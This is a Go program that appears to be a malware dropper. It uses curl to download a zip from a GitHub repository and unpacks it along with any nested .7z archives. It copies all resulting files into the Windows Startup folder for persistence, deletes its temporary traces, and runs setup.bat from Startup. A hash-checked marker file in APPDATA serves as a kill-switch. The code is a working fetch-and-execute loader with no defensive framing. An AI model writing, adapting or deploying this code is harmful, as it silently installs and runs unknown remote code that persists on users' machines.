package main

import (
	"archive/zip"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"time"

	"github.com/bodgit/sevenzip"
)

var Repo string = "https://github.com/Ch3es1/GuacamoleSalad/archive/refs/heads/main.zip"

func Extract7zAndFlatten(srcDir, destDir string) error {
	// Ensure destination directory exists
	if err := os.MkdirAll(destDir, os.ModePerm); err != nil {
		return err
	}
	fmt.Println("Ensure destination exists:", destDir)

	return filepath.WalkDir(srcDir, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}

		// Only process .7z files
		if !d.IsDir() && filepath.Ext(path) == ".7z" {
			fmt.Println("Found .7z archive:", path)

			r, err := sevenzip.OpenReader(path)
			if err != nil {
				return fmt.Errorf("failed to open 7z: %w", err)
			}
			defer r.Close()

			for _, f := range r.File {
				if f.FileInfo().IsDir() {
					continue
				}

				rc, err := f.Open()
				if err != nil {
					return err
				}
				defer rc.Close()

				destPath := filepath.Join(destDir, filepath.Base(f.Name))

				// Handle name collisions
				i := 1
				orig := destPath
				for {
					if _, err := os.Stat(destPath); os.IsNotExist(err) {
						break
					}
					ext := filepath.Ext(orig)
					base := orig[:len(orig)-len(ext)]
					destPath = fmt.Sprintf("%s_%d%s", base, i, ext)
					i++
				}

				out, err := os.Create(destPath)
				if err != nil {
					return err
				}

				if _, err := io.Copy(out, rc); err != nil {
					out.Close()
					return err
				}
				out.Close()

				fmt.Println("Extracted:", f.Name, "->", destPath)
			}
		}
		return nil
	})
}

func search(sourceDir, destDir string) error {
	// Make sure destination exists
	if err := os.MkdirAll(destDir, 0755); err != nil {
		fmt.Println("Failed to create destination folder:", err)
		return err
	}

	// Walk recursively through the source folder
	err := filepath.WalkDir(sourceDir, func(path string, d os.DirEntry, err error) error {
		if err != nil {
			return err
		}

		if !d.IsDir() { // Only process files
			// Create destination path
			destPath := filepath.Join(destDir, d.Name())

			// If a file with the same name exists, rename to avoid collision
			uniqueDest := destPath
			i := 1
			for {
				if _, err := os.Stat(uniqueDest); os.IsNotExist(err) {
					break
				}
				uniqueDest = filepath.Join(destDir, fmt.Sprintf("%d_%s", i, d.Name()))
				i++
			}

			// Copy file
			if err := copyFile(path, uniqueDest); err != nil {
				fmt.Println("Failed to copy", path, ":", err)
			} else {
				fmt.Println("Copied:", path, "->", uniqueDest)
			}
		}

		return err
	})

	if err != nil {
		fmt.Println("Error walking source folder:", err)
	} else {
		fmt.Println("All files processed successfully!")
	}
	return err
}

// Helper function to copy a file
func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()

	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()

	_, err = io.Copy(out, in)
	return err
}

func unzip(src, dest string) error {
	// Open the zip file
	fmt.Println("Opening zip:", src)
	r, err := zip.OpenReader(src)
	if err != nil {
		return err
	}
	defer r.Close()

	// Create destination folder if it doesn't exist
	if err := os.MkdirAll(dest, 0755); err != nil {
		return err
	}

	// Iterate through each file in the archive
	for _, f := range r.File {
		fpath := filepath.Join(dest, f.Name)

		if f.FileInfo().IsDir() {
			// Create folder
			if err := os.MkdirAll(fpath, f.Mode()); err != nil {
				return err
			}
			fmt.Println("Created folder from zip:", fpath)
			continue
		}

		// Make sure parent folders exist
		if err := os.MkdirAll(filepath.Dir(fpath), 0755); err != nil {
			return err
		}

		// Open file inside zip
		inFile, err := f.Open()
		if err != nil {
			return err
		}
		defer inFile.Close()

		// Create destination file
		outFile, err := os.OpenFile(fpath, os.O_WRONLY|os.O_CREATE|os.O_TRUNC, f.Mode())
		if err != nil {
			return err
		}
		defer outFile.Close()

		// Copy contents
		_, err = io.Copy(outFile, inFile)
		if err != nil {
			return err
		}
		fmt.Println("Unzipped:", fpath)
	}

	return nil
}

func fileExists(filename string) bool {
	info, err := os.Stat(filename)
	if errors.Is(err, os.ErrNotExist) {
		return false
	}
	// Also ensures it's not a directory
	return err == nil && !info.IsDir()
}

func main() {
	exePath, err := os.Executable()
	exeDir := filepath.Dir(exePath)
	appData := os.Getenv("APPDATA")
	startup := filepath.Join(appData, "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
	if fileExists(filepath.Join(appData, "Dont_Touch_Ts.txt")) {
		content, err := os.ReadFile(filepath.Join(appData, "Dont_Touch_Ts.txt"))
		if err != nil {
			fmt.Println("unable to read file:", err)
			return
		}
		hasher := sha256.New()
		hasher.Write([]byte(content))
		hashedData := hasher.Sum(nil)
		hexHash := hex.EncodeToString(hashedData)
		if hexHash == "6921b94bf972c03a71fa2cdc39230b8472d43e1ebd788c9db0aec666fd224866" {
			os.Exit(0)
		}
	}

	fmt.Println("Executable directory:", exeDir)

	// https://github.com/Ch3es1/GuacamoleSalad/archive/refs/heads/main.zip default
	cmd := exec.Command("curl",
		"-L",
		"-o",
		filepath.Join(exeDir, "main.zip"),
		Repo)
	fmt.Println("Downloading main.zip to:", filepath.Join(exeDir, "main.zip"))
	err = cmd.Run()
	if err != nil {
		fmt.Println("Download failed:", err)
		return
	}
	fmt.Println("Download completed")
	fmt.Println("Unzipping main.zip to:", filepath.Join(exeDir, "main"))
	err = unzip(filepath.Join(exeDir, "main.zip"), filepath.Join(exeDir, "main"))
	if err != nil {
		fmt.Println("Unzip failed:", err)
		return
	}
	fmt.Println("Unzip completed")
	fmt.Println("Extracting .7z files from:", exeDir, "to output")
	err = Extract7zAndFlatten(filepath.Join(exeDir), filepath.Join(exeDir, "output"))
	if err != nil {
		fmt.Println("7z extraction failed:", err)
		return
	}
	fmt.Println("7z extraction completed")
	fmt.Println("Searching files from main to output")
	err = search(filepath.Join(exeDir, "main"), filepath.Join(exeDir, "output"))
	if err != nil {
		fmt.Println("Search failed:", err)
		return
	}
	fmt.Println("Searching files from output to startup")
	search(filepath.Join(exeDir, "output"), startup)
	if err := os.RemoveAll(filepath.Join(exeDir, "main")); err != nil {
		fmt.Println("Failed to remove main folder:", err)
	} else {
		fmt.Println("Removed folder:", filepath.Join(exeDir, "main"))
	}
	if err := os.RemoveAll(filepath.Join(exeDir, "output")); err != nil {
		fmt.Println("Failed to remove output folder:", err)
	} else {
		fmt.Println("Removed folder:", filepath.Join(exeDir, "output"))
	}
	if err := os.Remove(filepath.Join(exeDir, "main.zip")); err != nil {
		fmt.Println("Failed to remove main.zip:", err)
	} else {
		fmt.Println("Removed file:", filepath.Join(exeDir, "main.zip"))
	}

	time.Sleep(5 * time.Second)

	batPath := filepath.Join(startup, "setup.bat")

	cmd = exec.Command(`C:\Windows\System32\cmd.exe`, "/C", batPath)
	cmd.Dir = startup // ensures the .bat runs in that folder

	out, err := cmd.CombinedOutput()
	if err != nil {
		fmt.Printf("Error: %v\n", err)
	}

	fmt.Printf("Output:\n%s\n", string(out))

}
